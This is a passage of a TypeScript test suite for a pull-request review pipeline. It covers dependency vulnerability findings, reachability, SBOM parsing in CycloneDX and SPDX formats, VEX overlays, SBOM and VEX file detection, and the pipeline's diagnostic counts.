    expect(result.securityFindings!.dependencies.length).toBeGreaterThanOrEqual(1);
    const dep = result.securityFindings!.dependencies[0]!;
    expect(dep.state.reachabilityState).toBe('reachable');
  });

  it('current dependency findings remain visible when reachability cannot be computed', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-noreachability',
                  summary: 'No reachability data',
                  severity: [{ type: 'CVSS_V3', score: '5.0' }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"some-pkg":"1.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { 'some-pkg': '1.0.0' } }),
          },
        ],
        // No fileContents provided — reachability should default to unknown
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    expect(result.securityFindings).toBeDefined();
    expect(result.securityFindings!.dependencies.length).toBeGreaterThanOrEqual(1);
    const dep = result.securityFindings!.dependencies[0]!;
    expect(dep.state.reachabilityState).toBe('unknown');
    // The dependency vulnerability is still tracked in securityFindings
    // even when reachability cannot be computed
    expect(result.scannerDiagnostics?.dependencyVulns).toBeGreaterThanOrEqual(1);
  });
});

// ---------------------------------------------------------------------------
// SBOM parsing (Task 8)
// ---------------------------------------------------------------------------

describe('SBOM parsing', () => {
  it('parses CycloneDX JSON SBOM with components', async () => {
    const { parseCycloneDXSBOM } = await import('../../src/security/dependency-sbom.js');

    const sbom = JSON.stringify({
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      components: [
        {
          type: 'library',
          name: 'lodash',
          version: '4.17.21',
          purl: 'pkg:npm/lodash@4.17.21',
          licenses: [{ license: { id: 'MIT' } }],
          supplier: { name: 'Lodash Team' },
        },
        {
          type: 'library',
          name: 'express',
          version: '4.18.2',
          licenses: [{ expression: 'MIT' }],
        },
      ],
    });

    const entries = parseCycloneDXSBOM(sbom);

    expect(entries).toHaveLength(2);
    expect(entries[0]).toMatchObject({
      name: 'lodash',
      version: '4.17.21',
      purl: 'pkg:npm/lodash@4.17.21',
      licenses: ['MIT'],
      supplier: 'Lodash Team',
    });
    expect(entries[1]).toMatchObject({
      name: 'express',
      version: '4.18.2',
      licenses: ['MIT'],
    });
    expect(entries[1]!.supplier).toBeUndefined();
  });

  it('returns empty array for malformed CycloneDX JSON', async () => {
    const { parseCycloneDXSBOM } = await import('../../src/security/dependency-sbom.js');

    expect(parseCycloneDXSBOM('')).toEqual([]);
    expect(parseCycloneDXSBOM('not json')).toEqual([]);
    expect(parseCycloneDXSBOM('{}')).toEqual([]);
    expect(parseCycloneDXSBOM('{"components": "not array"}')).toEqual([]);
    expect(parseCycloneDXSBOM('{"components": [null, 42, "str"]}')).toEqual([]);
    expect(parseCycloneDXSBOM('{"components": [{"name": "pkg"}]}')).toEqual([]);
  });

  it('parses SPDX JSON SBOM with packages', async () => {
    const { parseSPDXSBOM } = await import('../../src/security/dependency-sbom.js');

    const sbom = JSON.stringify({
      spdxVersion: 'SPDX-2.3',
      packages: [
        {
          name: 'react',
          versionInfo: '18.2.0',
          licenseConcluded: 'MIT',
          externalRefs: [
            {
              referenceCategory: 'PACKAGE-MANAGER',
              referenceType: 'purl',
              referenceLocator: 'pkg:npm/react@18.2.0',
            },
          ],
          supplier: 'Meta',
        },
        {
          name: 'vue',
          versionInfo: '3.4.0',
          licenseConcluded: 'NOASSERTION',
        },
      ],
    });

    const entries = parseSPDXSBOM(sbom);

    expect(entries).toHaveLength(2);
    expect(entries[0]).toMatchObject({
      name: 'react',
      version: '18.2.0',
      purl: 'pkg:npm/react@18.2.0',
      licenses: ['MIT'],
      supplier: 'Meta',
    });
    expect(entries[1]).toMatchObject({
      name: 'vue',
      version: '3.4.0',
      licenses: [],
    });
  });

  it('returns empty array for malformed SPDX JSON', async () => {
    const { parseSPDXSBOM } = await import('../../src/security/dependency-sbom.js');

    expect(parseSPDXSBOM('')).toEqual([]);
    expect(parseSPDXSBOM('null')).toEqual([]);
    expect(parseSPDXSBOM('{"packages": 123}')).toEqual([]);
  });

  it('auto-detects CycloneDX vs SPDX format', async () => {
    const { parseSBOMAuto } = await import('../../src/security/dependency-sbom.js');

    const cdx = JSON.stringify({
      bomFormat: 'CycloneDX',
      components: [{ name: 'a', version: '1.0', licenses: [] }],
    });
    const spdx = JSON.stringify({
      spdxVersion: 'SPDX-2.3',
      packages: [{ name: 'b', versionInfo: '2.0' }],
    });

    expect(parseSBOMAuto(cdx)).toEqual([expect.objectContaining({ name: 'a', version: '1.0' })]);
    expect(parseSBOMAuto(spdx)).toEqual([expect.objectContaining({ name: 'b', version: '2.0' })]);
    expect(parseSBOMAuto('')).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// VEX parsing (Task 8)
// ---------------------------------------------------------------------------

describe('VEX parsing', () => {
  it('parses OpenVEX format statements', async () => {
    const { parseVEXStatements } = await import('../../src/security/dependency-sbom.js');

    const vex = JSON.stringify({
      '@context': 'https://openvex.dev/ns/v0.2.0',
      statements: [
        {
          vulnerability: { name: 'CVE-2024-0001' },
          products: [{ '@id': 'pkg:npm/lodash@4.17.21' }],
          status: 'not_affected',
          justification: 'vulnerable_code_not_in_execute_path',
        },
        {
          vulnerability: { name: 'CVE-2024-0002' },
          products: ['pkg:npm/express@4.18.2'],
          status: 'fixed',
        },
      ],
    });

    const statements = parseVEXStatements(vex);

    expect(statements).toHaveLength(2);
    expect(statements[0]).toMatchObject({
      vulnerability: 'CVE-2024-0001',
      product: 'pkg:npm/lodash@4.17.21',
      status: 'not_affected',
      justification: 'vulnerable_code_not_in_execute_path',
    });
    expect(statements[1]).toMatchObject({
      vulnerability: 'CVE-2024-0002',
      product: 'pkg:npm/express@4.18.2',
      status: 'fixed',
    });
  });

  it('parses CycloneDX VEX format statements', async () => {
    const { parseVEXStatements } = await import('../../src/security/dependency-sbom.js');

    const vex = JSON.stringify({
      vulnerabilities: [
        {
          id: 'CVE-2024-0003',
          analysis: {
            state: 'not_affected',
            justification: 'code_not_reachable',
          },
          affects: [{ ref: 'lodash' }],
        },
        {
          id: 'CVE-2024-0004',
          analysis: {
            state: 'resolved',
          },
          affects: [{ ref: 'express' }],
        },
        {
          id: 'CVE-2024-0005',
          analysis: {
            state: 'in_triage',
          },
          affects: [],
        },
      ],
    });

    const statements = parseVEXStatements(vex);

    expect(statements).toHaveLength(3);
    expect(statements[0]).toMatchObject({
      vulnerability: 'CVE-2024-0003',
      product: 'lodash',
      status: 'not_affected',
      justification: 'code_not_reachable',
    });
    expect(statements[1]).toMatchObject({
      vulnerability: 'CVE-2024-0004',
      product: 'express',
      status: 'fixed',
    });
    expect(statements[2]).toMatchObject({
      vulnerability: 'CVE-2024-0005',
      product: '',
      status: 'under_investigation',
    });
  });

  it('returns empty array for invalid VEX JSON', async () => {
    const { parseVEXStatements } = await import('../../src/security/dependency-sbom.js');

    expect(parseVEXStatements('')).toEqual([]);
    expect(parseVEXStatements('not json')).toEqual([]);
    expect(parseVEXStatements('{}')).toEqual([]);
    expect(parseVEXStatements('{"statements": "not array"}')).toEqual([]);
    expect(parseVEXStatements('{"statements": [{"vulnerability": {}}]}')).toEqual([]);
  });

  it('skips statements with invalid status values', async () => {
    const { parseVEXStatements } = await import('../../src/security/dependency-sbom.js');

    const vex = JSON.stringify({
      statements: [
        {
          vulnerability: { name: 'CVE-2024-0001' },
          products: ['pkg:npm/lodash'],
          status: 'invalid_status',
        },
        {
          vulnerability: { name: 'CVE-2024-0002' },
          products: ['pkg:npm/express'],
          status: 'not_affected',
        },
      ],
    });

    const statements = parseVEXStatements(vex);
    expect(statements).toHaveLength(1);
    expect(statements[0]!.vulnerability).toBe('CVE-2024-0002');
  });
});

// ---------------------------------------------------------------------------
// VEX overlay application (Task 8)
// ---------------------------------------------------------------------------

describe('VEX overlay', () => {
  it('downgrades not_affected findings to informational severity', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'lodash',
        currentVersion: '4.17.19',
        advisoryId: 'CVE-2024-0001',
        severity: 'high',
        title: 'Prototype pollution',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-0001',
        product: 'lodash',
        status: 'not_affected',
        justification: 'vulnerable_code_not_in_execute_path',
      },
    ];

    const result = applyVEXOverlay(findings, vex);

    expect(result).toHaveLength(1);
    expect(result[0]!.severity).toBe('nit');
    expect(result[0]!.title).toContain('VEX: vulnerable_code_not_in_execute_path');
  });

  it('marks fixed findings with a VEX note', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'express',
        currentVersion: '4.17.0',
        advisoryId: 'CVE-2024-0002',
        severity: 'medium',
        title: 'Express vulnerability',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-0002',
        product: 'express',
        status: 'fixed',
      },
    ];

    const result = applyVEXOverlay(findings, vex);

    expect(result).toHaveLength(1);
    expect(result[0]!.title).toContain('VEX: fixed');
    expect(result[0]!.severity).toBe('medium');
  });

  it('adds investigation note for under_investigation status', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'react',
        currentVersion: '18.0.0',
        advisoryId: 'CVE-2024-0003',
        severity: 'high',
        title: 'React issue',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-0003',
        product: 'react',
        status: 'under_investigation',
      },
    ];

    const result = applyVEXOverlay(findings, vex);

    expect(result).toHaveLength(1);
    expect(result[0]!.title).toContain('VEX: under investigation');
    expect(result[0]!.severity).toBe('high');
  });

  it('does not modify affected findings', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'axios',
        currentVersion: '0.21.0',
        advisoryId: 'CVE-2024-0004',
        severity: 'critical',
        title: 'Axios vulnerability',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-0004',
        product: 'axios',
        status: 'affected',
      },
    ];

    const result = applyVEXOverlay(findings, vex);

    expect(result).toHaveLength(1);
    expect(result[0]!.title).toBe('Axios vulnerability');
    expect(result[0]!.severity).toBe('critical');
  });

  it('leaves unmatched findings unchanged', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'lodash',
        currentVersion: '4.17.19',
        advisoryId: 'CVE-2024-0001',
        severity: 'high',
        title: 'Prototype pollution',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-9999',
        product: 'other-pkg',
        status: 'not_affected',
      },
    ];

    const result = applyVEXOverlay(findings, vex);

    expect(result).toHaveLength(1);
    expect(result[0]!.title).toBe('Prototype pollution');
    expect(result[0]!.severity).toBe('high');
  });

  it('matches VEX statements case-insensitively on advisory ID', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'lodash',
        currentVersion: '4.17.19',
        advisoryId: 'GHSA-test-0001',
        severity: 'high',
        title: 'Test vuln',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'ghsa-test-0001',
        product: 'lodash',
        status: 'not_affected',
      },
    ];

    const result = applyVEXOverlay(findings, vex);
    expect(result[0]!.severity).toBe('nit');
  });

  it('empty product in VEX matches all packages for that vulnerability', async () => {
    const { applyVEXOverlay } = await import('../../src/security/dependency-sbom.js');

    const findings: import('../../src/review/contracts.js').DependencyVulnerability[] = [
      {
        packageName: 'lodash',
        currentVersion: '4.17.19',
        advisoryId: 'CVE-2024-0001',
        severity: 'high',
        title: 'Test vuln',
        ecosystemFile: 'package.json',
      },
    ];

    const vex: import('../../src/review/contracts.js').VEXStatement[] = [
      {
        vulnerability: 'CVE-2024-0001',
        product: '',
        status: 'not_affected',
      },
    ];

    const result = applyVEXOverlay(findings, vex);
    expect(result[0]!.severity).toBe('nit');
  });
});

// ---------------------------------------------------------------------------
// SBOM/VEX file detection (Task 8)
// ---------------------------------------------------------------------------

describe('SBOM/VEX file detection', () => {
  it('identifies SBOM files by name', async () => {
    const { isSBOMFile } = await import('../../src/security/dependency-sbom.js');

    expect(isSBOMFile('bom.json')).toBe('cyclonedx');
    expect(isSBOMFile('sbom.json')).toBe('cyclonedx');
    expect(isSBOMFile('cyclonedx.json')).toBe('cyclonedx');
    expect(isSBOMFile('sbom.cdx.json')).toBe('cyclonedx');
    expect(isSBOMFile('spdx.json')).toBe('spdx');
    expect(isSBOMFile('sbom.spdx.json')).toBe('spdx');
    expect(isSBOMFile('package.json')).toBeUndefined();
    expect(isSBOMFile('src/app.ts')).toBeUndefined();
  });

  it('identifies VEX files by name', async () => {
    const { isVEXFile } = await import('../../src/security/dependency-sbom.js');

    expect(isVEXFile('vex.json')).toBe(true);
    expect(isVEXFile('openvex.json')).toBe(true);
    expect(isVEXFile('vex.cdx.json')).toBe(true);
    expect(isVEXFile('package.json')).toBe(false);
    expect(isVEXFile('src/vex.ts')).toBe(false);
  });

  it('identifies SBOM/VEX files in subdirectories', async () => {
    const { isSBOMFile, isVEXFile } = await import('../../src/security/dependency-sbom.js');

    expect(isSBOMFile('security/bom.json')).toBe('cyclonedx');
    expect(isSBOMFile('.github/sbom.spdx.json')).toBe('spdx');
    expect(isVEXFile('security/vex.json')).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// Pipeline diagnostics with VEX counts (Task 8)
// ---------------------------------------------------------------------------

describe('pipeline diagnostics with SBOM/VEX', () => {
  it('pipeline diagnostics include vexAdjusted count when VEX file is present', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'CVE-2024-0001',
                  summary: 'Test vuln for VEX',
                  severity: [{ type: 'CVSS_V3', score: '7.0' }],
                  affected: [{ ranges: [{ events: [{ fixed: '2.0.0' }] }] }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"lodash":"1.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
          },
          {
            path: 'vex.json',
            content: JSON.stringify({
              statements: [
                {
                  vulnerability: { name: 'CVE-2024-0001' },
                  products: ['lodash'],
                  status: 'not_affected',
                  justification: 'code_not_reachable',
                },
              ],
            }),
          },
        ],
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    expect(result.diagnostics?.security).toBeDefined();
    expect(result.diagnostics!.security!.dependencies.vexAdjusted).toBeGreaterThanOrEqual(1);

    // The dependency finding should have VEX state set
    expect(result.securityFindings).toBeDefined();
    const dep = result.securityFindings!.dependencies[0]!;
    expect(dep.state.vexState).toBe('not_affected');
  });

  it('pipeline diagnostics include maliciousSuspected and suppressed counts', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return { results: [{ vulns: [] }] };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"lodash":"1.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
          },
        ],
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    // Even with no vulns, diagnostics should have the new count fields
    expect(result.diagnostics?.security?.dependencies).toMatchObject({
      knownVuln: expect.any(Number),
      reachable: expect.any(Number),
      fixable: expect.any(Number),
      maliciousSuspected: expect.any(Number),
      suppressed: expect.any(Number),
      vexAdjusted: expect.any(Number),
    });
  });

  it('invalid VEX file falls back to normal scan without error', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'CVE-2024-0001',
                  summary: 'Test vuln',
                  severity: [{ type: 'CVSS_V3', score: '7.0' }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"lodash":"1.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
          },
          {
            path: 'vex.json',
            content: 'THIS IS NOT VALID JSON {{{',
          },
        ],
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    // Should still find the vulnerability — invalid VEX doesn't break the scan
    expect(result.securityFindings!.dependencies.length).toBeGreaterThanOrEqual(1);
    expect(result.securityFindings!.dependencies[0]!.advisoryId).toBe('CVE-2024-0001');
    // VEX was invalid so no adjustment
    expect(result.diagnostics!.security!.dependencies.vexAdjusted).toBe(0);
  });

  it('degraded pipeline path also applies VEX overlay', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'CVE-2024-0001',
                  summary: 'Vuln for degraded VEX test',
                  severity: [{ type: 'CVSS_V3', score: '8.0' }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"lodash":"1.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
          },
          {
            path: 'vex.json',
            content: JSON.stringify({
              statements: [
                {
                  vulnerability: { name: 'CVE-2024-0001' },
                  products: ['lodash'],
                  status: 'not_affected',
                  justification: 'not_reachable',
                },
              ],
            }),
          },
        ],
      },
      {
        reviewEngine: {
          // Force degraded mode by throwing
          async review() {
            throw new Error('provider unavailable');
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    // In degraded mode, VEX should still be applied
    expect(result.securityFindings!.dependencies[0]!.state.vexState).toBe('not_affected');
    expect(result.diagnostics!.security!.dependencies.vexAdjusted).toBeGreaterThanOrEqual(1);
  });
});
